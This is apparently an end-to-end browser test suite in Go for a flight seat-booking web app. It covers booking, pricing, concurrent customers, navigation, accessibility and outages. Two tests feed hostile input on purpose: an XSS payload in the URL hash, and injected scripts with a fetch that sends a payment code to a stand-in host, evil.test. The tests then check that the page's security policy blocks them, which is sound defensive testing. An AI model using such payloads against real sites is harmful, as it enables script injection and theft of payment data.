//go:build e2eTest

package e2e

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/chromedp/cdproto/page"
	"github.com/chromedp/cdproto/runtime"
	"github.com/chromedp/chromedp"
	"github.com/chromedp/chromedp/kb"
	"github.com/stretchr/testify/require"
	"go.temporal.io/sdk/testsuite"
)

// startBrowser starts a headless Chrome with an empty profile of its own.
func startBrowser(t *testing.T) context.Context {
	t.Helper()

	allocator, stop := chromedp.NewExecAllocator(context.Background(), chromedp.DefaultExecAllocatorOptions[:]...)
	t.Cleanup(stop)

	browser, closeBrowser := chromedp.NewContext(allocator)
	t.Cleanup(closeBrowser)
	require.NoError(t, chromedp.Do(browser), "browser tests need Chrome")

	return browser
}

// customer is one person at a browser, sharing nothing with other customers.
type customer struct {
	t   *testing.T
	ctx context.Context
	url string
}

func newCustomer(t *testing.T, browser context.Context, s *stack) *customer {
	t.Helper()

	var (
		mu       sync.Mutex
		problems []string
	)

	tab, closeTab := chromedp.NewContext(browser, chromedp.WithNewBrowserContext(), chromedp.WithListener(func(event any) {
		mu.Lock()
		defer mu.Unlock()

		switch event := event.(type) {
		case *runtime.EventExceptionThrown:
			problems = append(problems, fmt.Sprintf("%+v", event.ExceptionDetails))
		case *page.EventJavascriptDialogOpening:
			problems = append(problems, "dialog: "+event.Message)
		}
	}))
	require.NoError(t, chromedp.Do(tab)) // the tab must not depend on the timeout
	ctx, cancel := context.WithTimeout(tab, 60*time.Second)

	t.Cleanup(func() {
		cancel()
		closeTab()
		mu.Lock()
		defer mu.Unlock()

		require.Empty(t, problems, "errors in the page")
	})
	c := &customer{t: t, ctx: ctx, url: s.url}
	c.do(chromedp.EmulateViewport(1200, 1000), chromedp.Navigate(s.url))
	c.see("#flight-list", "Choose seats")

	return c
}

func (this *customer) do(actions ...chromedp.Action[chromedp.Void]) {
	this.t.Helper()
	require.NoError(this.t, chromedp.Do(this.ctx, actions...))
}

func (this *customer) eval(js string) string {
	this.t.Helper()
	result, err := chromedp.Run(this.ctx, chromedp.Evaluate[string](`String(`+js+`)`))
	require.NoError(this.t, err)

	return result
}

// see waits until the visible text of an element contains want.
func (this *customer) see(selector, want string) {
	this.t.Helper()
	this.until(fmt.Sprintf(`document.querySelector(%q)?.checkVisibility() && document.querySelector(%q).innerText`,
		selector, selector), want)
}

func (this *customer) until(js, want string) {
	this.t.Helper()

	var last string
	for deadline := time.Now().Add(40 * time.Second); time.Now().Before(deadline); time.Sleep(50 * time.Millisecond) {
		if last = this.eval(js); strings.Contains(last, want) {
			return
		}
	}

	this.t.Fatalf("waited for %q, but %s is %q", want, js, last)
}

func (this *customer) hidden(selector string) {
	this.t.Helper()
	this.until(fmt.Sprintf(`document.querySelector(%q).checkVisibility()`, selector), "false")
}

// click uses the mouse, so something covering the element makes the test fail.
func (this *customer) click(selector string) {
	this.t.Helper()
	this.do(chromedp.Click(chromedp.CSS(selector)))
}

func (this *customer) openFlight(id string) {
	this.t.Helper()
	this.click(fmt.Sprintf(`button[data-flight="%s"]`, id))
	this.see("#status", "Choosing seats")
	this.until(`document.querySelectorAll("#seats button").length > 0`, "true")
}

func seat(id string) string { return fmt.Sprintf(`#seats button[data-id="%s"]`, id) }

func (this *customer) seeSeat(id, status string) {
	this.t.Helper()
	this.until(fmt.Sprintf(`document.querySelector('%s')?.getAttribute("aria-label")`, seat(id)), id+", "+status)
}

func (this *customer) take(id string) {
	this.t.Helper()
	this.click(seat(id))
	this.seeSeat(id, "yours")
	this.until(`document.querySelector("#pay").disabled`, "false")
}

func (this *customer) pay(code string) {
	this.t.Helper()
	this.do(chromedp.SendKeys(chromedp.CSS("#code"), code))
	this.click("#pay")
}

func (this *customer) orderID() string {
	this.t.Helper()
	return this.eval(`history.state?.orderId`)
}

// order asks the server from inside the page, which has the order's cookie.
func (this *customer) order() reply {
	this.t.Helper()
	raw := this.eval(`(() => {
		const request = new XMLHttpRequest();
		request.open("GET", "/api/orders/" + history.state.orderId, false);
		request.send();
		return request.responseText;
	})()`)

	var r reply
	require.NoError(this.t, json.Unmarshal([]byte(raw), &r), raw)

	return r
}

// TestBrowser walks through the web app. Every test keeps to its own seats.
func TestBrowser(t *testing.T) {
	t.Parallel()
	s := newStack(t, testsuite.DevServerOptions{}, "PAYMENT_DELAY=1500ms")
	browser := startBrowser(t)

	tests := map[string]func(*testing.T, func() *customer, *stack){
		"book two seats":               testBookTwoSeats,
		"prices and bags":              testPricesAndBags,
		"two customers see each other": testTwoCustomers,
		"beaten to a seat":             testBeatenToSeat,
		"wrong code":                   testWrongCode,
		"impatient clicking":           testImpatientClicking,
		"reload, back and forward":     testNavigation,
		"leaving during a change":      testLeavingDuringChange,
		"same order in two tabs":       testTwoTabs,
		"one number, two days":         testTwoDepartures,
		"shared link":                  testSharedLink,
		"stranger with an order ID":    testStranger,
		"keyboard only":                testKeyboard,
		"phone":                        testPhone,
		"strange links":                testStrangeLinks,
		"injected code":                testInjectedCode,
	}
	for name, test := range tests {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			test(t, func() *customer { return newCustomer(t, browser, s) }, s)
		})
	}
}

func testBookTwoSeats(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.see("#flight-list", "Tel Aviv to London")
	c.openFlight(london)
	c.see("#timer", "--:--")
	c.take("1A")
	c.see("#timer", "14:5")
	c.see("#total", "$649.00")
	c.take("1B")
	c.see("#chosen", "1A, 1B")
	c.see("#total", "$1,298.00")

	c.pay("12345")
	c.see("#status", "Paying")
	c.see("#timer-label", "Timer stopped")
	c.hidden("#payment")
	c.see("#status", "Confirmed")
	c.seeSeat("1A", "yours")

	c.click("#again")
	c.openFlight(london)
	c.seeSeat("1A", "sold")
	c.click(seat("1A"))
	c.see("#chosen", "None")
}

func bag(id string, step int) string {
	return fmt.Sprintf(`#bag-list button[data-bag="%s"][data-step="%d"]`, id, step)
}

func testPricesAndBags(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.see("#flight-list", "Seats from $249.00")
	c.openFlight(london)
	c.see("#seats", "Business, $649.00")
	c.see("#seats", "Extra legroom, $319.00")
	c.seeSeat("10A", "free, Economy, $249.00")

	c.click(bag("checked", 1)) // no seat, no bags
	require.Empty(t, c.order().Bags)
	c.take("10A")
	c.take("4F")
	c.see("#total", "$568.00")

	for _, want := range []string{"1", "2", "3", "4"} {
		c.click(bag("checked", 1))
		c.see(`#bag-list output[data-bag="checked"]`, want)
		c.until(`document.querySelector("#pay").disabled`, "false")
	}

	c.click(bag("checked", 1)) // two seats carry four
	c.see("#total", "$748.00")
	c.click(seat("4F"))
	c.see("#message", "some bags were removed")
	c.see("#total", "$339.00")
	c.until(`document.querySelector("#pay").disabled`, "false")
	c.click(bag("checked", -1))
	c.see("#total", "$294.00")
	c.until(`document.querySelector("#pay").disabled`, "false")

	c.pay("12345")
	c.see("#status", "Confirmed")
	c.see("#chosen-bags", "1 × Checked bag, 23 kg")
	c.hidden("#bags")
	c.do(chromedp.Reload())
	c.see("#total", "$294.00")
}

func testTwoCustomers(t *testing.T, visit func() *customer, _ *stack) {
	first, second := visit(), visit()
	first.openFlight(london)
	second.openFlight(london)
	first.take("2A")
	second.seeSeat("2A", "on hold")
	second.click(seat("2A"))
	second.see("#chosen", "None")

	first.click(seat("2A"))
	first.see("#status", "Choosing seats")
	first.see("#timer", "--:--")
	second.seeSeat("2A", "free")
	second.take("2A")
	first.seeSeat("2A", "on hold")
}

// The seat still looks free, because the map is slow to refresh, but is gone.
func testBeatenToSeat(t *testing.T, visit func() *customer, s *stack) {
	c := visit()
	c.openFlight(london)
	c.take("3A")
	c.eval(`(() => {
		const real = window.fetch;
		window.fetch = (url, options) => url.endsWith("/seats") && options.method === "GET" ? new Promise(() => {}) : real(url, options);
	})()`)
	time.Sleep(1500 * time.Millisecond) // for a refresh already on its way
	s.newOrder(t, london, "3B")

	c.seeSeat("3B", "free")
	c.click(seat("3B"))
	c.see("#alert", "Someone else just took 3B. Your seats have not changed.")
	c.see("#chosen", "3A")
	c.see("#status", "Seats on hold")
}

func testWrongCode(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.openFlight(london)
	c.until(`document.querySelector("#pay").disabled`, "true")
	c.take("4A")

	for _, code := range []string{"", "123", "12a45"} {
		c.eval(`document.querySelector("#code").value = ""`)
		c.pay(code)
		c.until(`document.querySelector("#code").checkValidity()`, "false")
		require.Equal(t, "held", c.order().Status)
	}

	c.eval(`document.querySelector("#code").value = ""`)
	c.pay("1234567") // the field takes five
	c.see("#status", "Confirmed")
}

func testImpatientClicking(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.openFlight(london)
	c.eval(`["5A","5B","5C","5A","5D"].forEach((id) => document.querySelector('[data-id="' + id + '"]').click())`)
	c.see("#status", "Seats on hold")
	c.until(`document.querySelector("#pay").disabled`, "false")
	require.Equal(t, strings.Join(c.order().Seats, ", "), c.eval(`document.querySelector("#chosen").innerText`))

	c.do(chromedp.SendKeys(chromedp.CSS("#code"), "12345"))
	c.eval(`[1,2,3,4,5].forEach(() => document.querySelector("#pay").click())`)
	c.see("#status", "Confirmed")
	c.hidden("#alert")
	require.Equal(t, 1, c.order().PaymentAttempt)
}

func testNavigation(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.openFlight(london)
	c.take("6A")
	c.do(chromedp.Reload())
	c.see("#chosen", "6A")
	c.see("#timer", "14:")
	c.do(chromedp.NavigateBack())
	c.see("#flights", "Where to?")
	c.hidden("#booking")
	c.do(chromedp.NavigateForward())
	c.see("#chosen", "6A")
	c.seeSeat("6A", "yours")

	c.pay("12345")
	c.see("#status", "Paying")
	c.do(chromedp.Reload())
	c.see("#status", "Confirmed")
}

// On a slow network, the reply to a change can arrive when the customer is
// already opening another page. It must not disturb that page.
func testLeavingDuringChange(t *testing.T, visit func() *customer, _ *stack) {
	for name, next := range map[string]struct {
		seat string
		open func(c *customer)
		want string
	}{
		"to another flight": {seat: "10F", want: "Paris", open: func(c *customer) {
			c.click(fmt.Sprintf(`button[data-flight="%s"]`, paris))
		}},
		"and back to the same order": {seat: "10B", want: "London", open: func(c *customer) {
			c.do(chromedp.NavigateForward())
		}},
	} {
		t.Run(name, func(t *testing.T) {
			c := visit()
			c.t = t
			c.openFlight(london)
			// Hold back the change, and what the next page asks, until told.
			c.eval(`(() => {
				const send = window.fetch;
				const wait = (gate) => new Promise((open) => { window[gate] = open; });
				window.fetch = async (path, options) => {
					if (options.method === "PUT") await wait("replyToChange");
					else if (window.leaving && path.startsWith("/api/orders/")) await wait("replyToPage");
					return send(path, options);
				};
			})()`)
			c.click(seat(next.seat))
			c.until(`typeof window.replyToChange`, "function")
			c.do(chromedp.NavigateBack())
			c.see("#flights", "Where to?")
			c.eval(`window.leaving = true`)
			next.open(c)
			c.until(`typeof window.replyToPage`, "function")

			c.eval(`(window.leaving = false, window.replyToChange())`)
			time.Sleep(500 * time.Millisecond) // the late reply is handled first
			c.eval(`window.replyToPage()`)

			c.see("#route", next.want)
			c.until(`document.querySelectorAll('#seats button[aria-disabled="false"]').length > 0`, "true")
		})
	}
}

// Duplicating a tab copies its history, and with it the order.
func testTwoTabs(t *testing.T, visit func() *customer, _ *stack) {
	first := visit()
	first.openFlight(london)
	first.take("7A")
	second := first.newTab()
	second.reopen(first.orderID())
	second.see("#chosen", "7A")
	second.take("7B")
	first.see("#chosen", "7A, 7B")
	first.pay("12345")
	second.see("#status", "Confirmed")
	second.hidden("#payment")
}

func (this *customer) newTab() *customer {
	this.t.Helper()
	tab, closeTab := chromedp.NewContext(this.ctx)
	this.t.Cleanup(closeTab)
	second := &customer{t: this.t, ctx: tab, url: this.url}
	second.do(chromedp.Navigate(this.url))
	second.see("#flight-list", "Choose seats")

	return second
}

// reopen loads the page with a history entry that has the given order.
func (this *customer) reopen(orderID string) {
	this.t.Helper()
	this.eval(fmt.Sprintf(`history.replaceState({ orderId: %q }, "", %q)`, orderID, "#"+london))
	this.do(chromedp.Reload())
}

// The same flight number on another day is another plane.
func testTwoDepartures(t *testing.T, visit func() *customer, _ *stack) {
	first, second := visit(), visit()
	first.openFlight(london)
	first.take("10E")
	second.openFlight(laterLY315)
	second.seeSeat("10E", "free")
	second.take("10E")

	for _, c := range []*customer{first, second} {
		c.see("#departure", "LY315")
	}

	require.NotEqual(t, first.eval(`document.querySelector("#departure").innerText`),
		second.eval(`document.querySelector("#departure").innerText`))
	require.Equal(t, "4", first.eval(`new Set([...document.querySelectorAll("#flight-list button")]
		.map((button) => button.getAttribute("aria-label"))).size`), "two buttons sound the same")
}

// A link to the page is a link to the flight. Each person gets an own order.
func testSharedLink(t *testing.T, visit func() *customer, _ *stack) {
	first, second := visit(), visit()
	first.openFlight(london)
	first.take("10C")
	link := first.eval(`location.href`)
	require.Equal(t, first.url+"/#"+london, link)

	second.do(chromedp.Navigate(link))
	second.see("#route", "Tel Aviv to London")
	second.see("#status", "Choosing seats")
	second.seeSeat("10C", "on hold")
	second.see("#chosen", "None")
	require.NotEqual(t, first.orderID(), second.orderID())
	second.take("10D")
	second.do(chromedp.Reload())
	second.see("#chosen", "10D")
	first.see("#chosen", "10C")
	first.seeSeat("10D", "on hold")
}

// Even someone who has the order's ID cannot open it in another browser.
func testStranger(t *testing.T, visit func() *customer, _ *stack) {
	owner, stranger := visit(), visit()
	owner.openFlight(london)
	owner.take("9C")
	stranger.reopen(owner.orderID())
	stranger.see("#alert", "order not found")
	stranger.see("#flights", "Where to?")
	stranger.hidden("#booking")
	stranger.do(chromedp.Reload()) // the useless order is forgotten
	stranger.see("#flights", "Where to?")
	stranger.hidden("#alert")
	owner.take("9D")
}

func testKeyboard(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.do(chromedp.Focus(chromedp.CSS(`button[data-flight="`+london+`"]`)), chromedp.KeyEvent(kb.Enter))
	c.see("#status", "Choosing seats")
	c.until(`document.querySelectorAll("#seats button").length > 0`, "true")
	c.do(chromedp.Focus(chromedp.CSS(seat("8A"))), chromedp.KeyEvent(kb.Enter))
	c.seeSeat("8A", "yours")
	c.do(chromedp.KeyEvent(kb.Tab))
	c.until(`document.activeElement.dataset.id`, "8B")
	c.until(`document.querySelector("#pay").disabled`, "false")
	c.do(chromedp.KeyEvent(" "))
	c.seeSeat("8B", "yours")
	c.until(`document.querySelector("#pay").disabled`, "false")
	c.do(chromedp.SendKeys(chromedp.CSS("#code"), "12345"+kb.Enter))
	c.see("#status", "Confirmed")
}

func testPhone(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.do(chromedp.EmulateViewport(360, 740, chromedp.EmulateMobile))

	fits := func() {
		t.Helper()
		require.Equal(t, "true", c.eval(`document.documentElement.scrollWidth <= 360`), "the page scrolls sideways")
	}
	fits()
	c.openFlight(london)
	c.take("9A")
	c.take("9F")
	fits()
	c.pay("12345")
	c.see("#status", "Confirmed")
	fits()
}

func testStrangeLinks(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	for _, hash := range []string{
		"nope", "3f0e9f4e-6d1c-4d63-9d3c-0d5a3c1b2a11", "../flights", "%", "<img src=x onerror=alert(1)>",
	} {
		c.eval(fmt.Sprintf(`location.hash = %q`, hash))
		c.see("#alert", "flight not found")
		c.see("#flights", "Where to?")
		c.eval(`location.hash = ""`)
		c.hidden("#alert")
	}

	c.openFlight(london)
}

// If a mistake ever let foreign text become HTML, the browser must still refuse
// to run it, or to send anything elsewhere.
func testInjectedCode(t *testing.T, visit func() *customer, _ *stack) {
	c := visit()
	c.eval(`(() => {
		window.ran = [];
		window.blocked = [];
		document.addEventListener("securitypolicyviolation", (event) => blocked.push(event.effectiveDirective));
		document.querySelector("#alert").innerHTML = '<img src="data:," onerror="ran.push(1)">';
		const inline = document.createElement("script");
		inline.textContent = "ran.push(2)";
		const foreign = document.createElement("script");
		foreign.src = "https://evil.test/x.js";
		document.body.append(inline, foreign);
		fetch("https://evil.test/?code=12345").catch(() => {});
	})()`)

	for _, directive := range []string{"script-src-attr", "script-src-elem", "connect-src"} {
		c.until(`blocked.join()`, directive)
	}

	c.until(`blocked.filter((directive) => directive === "script-src-elem").length`, "2")
	require.Empty(t, c.eval(`ran.join()`))
	c.openFlight(london)
}

// TestBrowserBadLuck has short holds and a payment provider that always declines.
func TestBrowserBadLuck(t *testing.T) {
	t.Parallel()
	s := newStack(t, testsuite.DevServerOptions{}, "HOLD_DURATION=8s", "PAYMENT_FAILURE_RATE=1", "PAYMENT_DELAY=1s")
	browser := startBrowser(t)

	t.Run("time runs out", func(t *testing.T) {
		t.Parallel()
		c := newCustomer(t, browser, s)
		c.openFlight(london)
		c.take("1A")
		c.see("#timer", "00:0")
		c.until(`document.querySelector("#timer").classList.contains("urgent")`, "true")
		c.see("#status", "Expired")
		c.see("#message", "You were not charged")
		c.see("#chosen", "None")
		c.hidden("#payment")
		c.click("#again")
		c.openFlight(london)
		c.take("1A")
	})
	t.Run("payment fails", func(t *testing.T) {
		t.Parallel()
		c := newCustomer(t, browser, s)
		c.openFlight(london)
		c.take("2A")
		c.pay("12345")

		for _, attempt := range []string{"1 of 3", "2 of 3", "3 of 3"} {
			c.see("#attempt", attempt)
		}

		c.see("#status", "Payment failed")
		c.see("#message", "not charged")
		c.seeSeat("2A", "free")
	})
}

// TestBrowserLosesServer restarts the server under an open page.
func TestBrowserLosesServer(t *testing.T) {
	t.Parallel()
	s := newStack(t, testsuite.DevServerOptions{})
	c := newCustomer(t, startBrowser(t), s)
	c.openFlight(london)
	c.take("1A")
	s.server.end(t, syscall.SIGTERM)
	c.see("#alert", "Cannot reach the server")
	c.click(seat("1B"))
	c.see("#chosen", "1A")

	s.startServer(t)
	c.hidden("#alert")
	c.see("#chosen", "1A")
	c.pay("12345")
	c.see("#status", "Confirmed")
}
